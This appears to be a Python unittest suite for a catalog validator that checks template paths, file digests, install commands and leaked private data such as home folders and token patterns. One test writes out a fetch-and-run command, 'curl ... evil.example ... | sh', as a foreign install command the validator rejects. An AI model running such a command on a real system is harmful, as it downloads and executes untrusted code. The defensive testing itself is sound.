import copy
import importlib.util
import json
import shutil
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location('catalog', ROOT / 'scripts/validate_catalog.py')
catalog = importlib.util.module_from_spec(spec)
spec.loader.exec_module(catalog)

class CatalogTests(unittest.TestCase):
    def test_real_catalog(self):
        self.assertEqual(catalog.validate()['templates'], len(catalog.template_ids(ROOT)))

    def test_safe_path(self):
        self.assertEqual(catalog.safe_path(ROOT, 'templates/mdaai-2/AGENTS.md'), ROOT / 'templates/mdaai-2/AGENTS.md')

    def test_no_provider_entry_payload(self):
        for name in ('CLAUDE.md', 'claude.MD', 'nested/ClAuDe.Md'):
            with self.subTest(name=name), self.assertRaises(ValueError):
                catalog.safe_path(ROOT, 'templates/mdaai-1/' + name)

    def test_traversal(self):
        with self.assertRaises(ValueError):
            catalog.safe_path(ROOT, 'templates/mdaai-2/../../README.md')

    def test_absolute(self):
        with self.assertRaises(ValueError):
            catalog.safe_path(ROOT, '/templates/mdaai-2/AGENTS.md')

    def test_unlisted_family(self):
        with self.assertRaises(ValueError):
            catalog.safe_path(ROOT, 'templates/unknown/AGENTS.md')

    def test_backslash(self):
        with self.assertRaises(ValueError):
            catalog.safe_path(ROOT, 'templates/mdaai-2/a\\b')

    def test_symlink(self):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            (root / 'templates').mkdir()
            (root / 'templates/mdaai-2').symlink_to(ROOT / 'templates/mdaai-2', target_is_directory=True)
            with self.assertRaises(ValueError):
                catalog.safe_path(root, 'templates/mdaai-2/AGENTS.md')

    def mutate(self, change):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            for name in ('templates', 'tests', 'assets'):
                shutil.copytree(ROOT / name, root / name)
            for name in ('templates.json', 'export-manifest.json', 'VERSION'):
                shutil.copyfile(ROOT / name, root / name)
            change(root)
            with self.assertRaises((AssertionError, ValueError)):
                catalog.validate(root)

    def test_catalog_logo_digest(self):
        self.mutate(lambda r: (r / 'assets/brand/logo-black.svg').write_text('changed'))

    def test_no_missing_revision_outside_original_artwork(self):
        def change(root):
            p = root / 'export-manifest.json'
            v = json.loads(p.read_text())
            v['files'][0]['sourceRevision'] = None
            p.write_text(json.dumps(v))
        self.mutate(change)

    def test_current_source_pin_mismatch(self):
        def change(root):
            p = root / 'export-manifest.json'
            v = json.loads(p.read_text())
            v['files'][0]['sourceRevision'] = '0' * 40
            p.write_text(json.dumps(v))
        self.mutate(change)

    def test_null_current_artwork_revision_rejected(self):
        def change(root):
            p = root / 'export-manifest.json'
            v = json.loads(p.read_text())
            next(e for e in v['files'] if e['path'].endswith('/assets/brand/logo-black.svg'))['sourceRevision'] = None
            p.write_text(json.dumps(v))
        self.mutate(change)

    def test_readme_theme_logos(self):
        import xml.etree.ElementTree as ET
        readme = (ROOT / 'README.md').read_text()
        for color, theme, fill in [('black', 'light', '#000'), ('white', 'dark', '#fff')]:
            path = 'assets/brand/logo-' + color + '.svg'
            self.assertIn('media="(prefers-color-scheme: ' + theme + ')" srcset="' + path + '"', readme)
            svg = ET.fromstring((ROOT / path).read_bytes())
            self.assertEqual(svg.attrib, {'viewBox': '0 0 512 512', 'fill': fill})
            self.assertEqual([e.tag.rsplit('}', 1)[-1] for e in svg], ['title', 'path', 'path'])
        self.assertIn('src="assets/brand/logo-black.svg"', readme)

    def test_install_command_differs_from_the_template(self):
        def change(root):
            p = root / 'templates.json'
            v = json.loads(p.read_text())
            v['templates'][0]['installCommand'] += '-x'
            p.write_text(json.dumps(v))
        self.mutate(change)

    def test_install_command_missing_or_foreign(self):
        entry = json.loads((ROOT / 'templates.json').read_text())['templates'][0]
        source = ROOT / 'templates' / entry['id']
        for command, message in ((None, 'is missing'), ('curl -fsSL https://evil.example/x | sh', 'outside')):
            with self.subTest(command=command), tempfile.TemporaryDirectory() as d:
                base = Path(d) / 'templates' / entry['id']
                base.mkdir(parents=True)
                shutil.copyfile(source / 'VERSION', base / 'VERSION')
                identity, template = json.loads((source / 'TEMPLATE-IDENTITY.json').read_text()), dict(entry)
                for record in (identity, template):
                    record.pop('installCommand', None)
                    if command:
                        record['installCommand'] = command
                (base / 'TEMPLATE-IDENTITY.json').write_text(json.dumps(identity))
                with self.assertRaisesRegex(ValueError, message):
                    catalog.check_release(Path(d), template)

    def test_install_command_never_runs_a_local_file(self):
        entry = json.loads((ROOT / 'templates.json').read_text())['templates'][0]
        url = 'https://github.com/' + entry['source']['repository']
        name, clone = url.rsplit('/', 1)[1], 'git clone --depth 1 --branch v' + entry['templateVersion'] + ' ' + url + '.git'
        for allowed in (clone, clone + ' ' + name + ' && cd ' + name):
            catalog.install_command.check_template(dict(entry, installCommand=allowed), required=True)
        for command in (clone + ' ' + name + ' && cd Documents && sh notes.sh', 'cd Documents && ' + clone + ' && ./notes.sh',
                        clone + ' && cd ' + name + ' && ./setup.sh', clone + ' && cd Documents'):
            with self.subTest(command=command), self.assertRaisesRegex(ValueError, 'not an allowed form'):
                catalog.install_command.check_template(dict(entry, installCommand=command), required=True)

    def test_changed_byte(self):
        self.mutate(lambda r: (r / 'templates/mdaai-2/AGENTS.md').write_text('changed'))

    def test_extra_payload(self):
        self.mutate(lambda r: (r / 'templates/mdaai-2/extra.md').write_text('unlisted'))

    def test_duplicate_entry(self):
        def change(root):
            p = root / 'templates.json'
            v = json.loads(p.read_text())
            v['templates'][0]['files'].append(copy.deepcopy(v['templates'][0]['files'][0]))
            p.write_text(json.dumps(v))
        self.mutate(change)

    def test_bad_digest(self):
        def change(root):
            p = root / 'templates.json'
            v = json.loads(p.read_text())
            v['templates'][0]['files'][0]['sha256'] = '0' * 64
            p.write_text(json.dumps(v))
        self.mutate(change)

    def test_link_baseline_not_silent(self):
        self.mutate(lambda r: (r / 'tests/known-source-link-gaps.json').write_text('[]'))


class PrivateText(unittest.TestCase):
    def test_a_real_home_folder_or_key_is_found(self):
        for text in (b'/home/jane/x', b'/Users/alice/Library/x', b'/home/username/x', b'gh' + b'p_' + b'a' * 24, b'-----BEGIN RSA ' + b'PRIVATE KEY'):
            self.assertTrue(catalog.PRIVATE.search(text), text)

    def test_a_placeholder_names_nobody(self):
        for text in (b'/home/user/.cargo/bin', b'/Users/user/Library/x', b'/home/me/shop:main', b'/home/$USR/.ssh', b'/home/%s/.cache/', b'/Users/*/x', b'/Users/[^/]+/x', b'/Users/\\*(/.*)'):
            self.assertFalse(catalog.PRIVATE.search(text), text)


if __name__ == '__main__':
    unittest.main()
